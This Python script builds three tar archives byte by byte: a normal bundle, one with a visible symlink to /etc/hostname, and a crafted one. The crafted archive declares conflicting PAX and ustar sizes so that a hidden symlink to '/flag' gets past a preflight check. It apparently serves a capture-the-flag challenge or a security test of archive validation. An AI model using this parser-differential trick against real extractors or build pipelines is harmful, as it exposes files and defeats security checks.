#!/usr/bin/env python3
"""制品包构造器：生成正常/含链接/双视图差异三类 tar（字节级手工布局）。"""
import sys, tarfile, io

B = 512

def header(name, size, typeflag=b"0", linkname=b"", mtime=1765000000):
    h = bytearray(B)
    def put(off, data, ln):
        data = data[:ln]
        h[off:off + len(data)] = data
    put(0, name.encode(), 100)
    put(100, b"0000644\0", 8)
    put(108, b"0000000\0", 8)
    put(116, b"0000000\0", 8)
    put(124, ("%011o\0" % size).encode(), 12)
    put(136, ("%011o\0" % mtime).encode(), 12)
    h[148:156] = b"        "
    put(156, typeflag, 1)
    put(157, linkname.encode() if isinstance(linkname, str) else linkname, 100)
    put(257, b"ustar\0", 6)
    put(263, b"00", 2)
    put(265, b"ingot\0", 32)
    put(297, b"ingot\0", 32)
    h[148:156] = ("%06o\0 " % sum(h)).encode()
    return bytes(h)

def pax_records(recs):
    out = b""
    for k, v in recs.items():
        body = (" %s=%s\n" % (k, v)).encode()
        n = len(body) + len(str(len(body) + 1))
        while True:
            line = (str(n).encode() + body)
            if len(line) == n: break
            n = len(line)
        out += line
    return out

def pad(data):
    return data + b"\0" * ((B - len(data) % B) % B)

def normal(out):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for name, text in [("docs/readme.txt", b"Ingot Repo release bundle.\n"),
                           ("src/version.txt", b"ingot-core 1.4.2\n")]:
            ti = tarfile.TarInfo(name)
            ti.size = len(text)
            tf.addfile(ti, io.BytesIO(text))
    open(out, "wb").write(buf.getvalue())

def direct_link(out):
    # 含可见符号链接：预检（GNU tar）应拒绝
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        ti = tarfile.TarInfo("docs/readme.txt")
        data = b"placeholder\n"
        ti.size = len(data)
        tf.addfile(ti, io.BytesIO(data))
        ln = tarfile.TarInfo("docs/usage.txt")
        ln.type = tarfile.SYMTYPE
        ln.linkname = "/etc/hostname"
        tf.addfile(ln)
    open(out, "wb").write(buf.getvalue())

def crafted(out):
    # PAX 声明 size=2048，ustar 基头 size=0：
    # 遵循 PAX 的解析器看到 notes.txt(2048B)；按基头推进的解析器把内容区当后续头
    content = header("docs/usage.txt", 0, b"2", "/flag") + b"\0" * (2048 - B)
    blob = b"".join([
        header("PaxHeaders/notes.txt", len(pax_records({"size": "2048"})), b"x"),
        pad(pax_records({"size": "2048"})),
        header("notes.txt", 0, b"0"),
        content,
        b"\0" * (2 * B),
    ])
    open(out, "wb").write(blob)

kind, out = sys.argv[1], sys.argv[2]
{"normal": normal, "link": direct_link, "crafted": crafted}[kind](out)
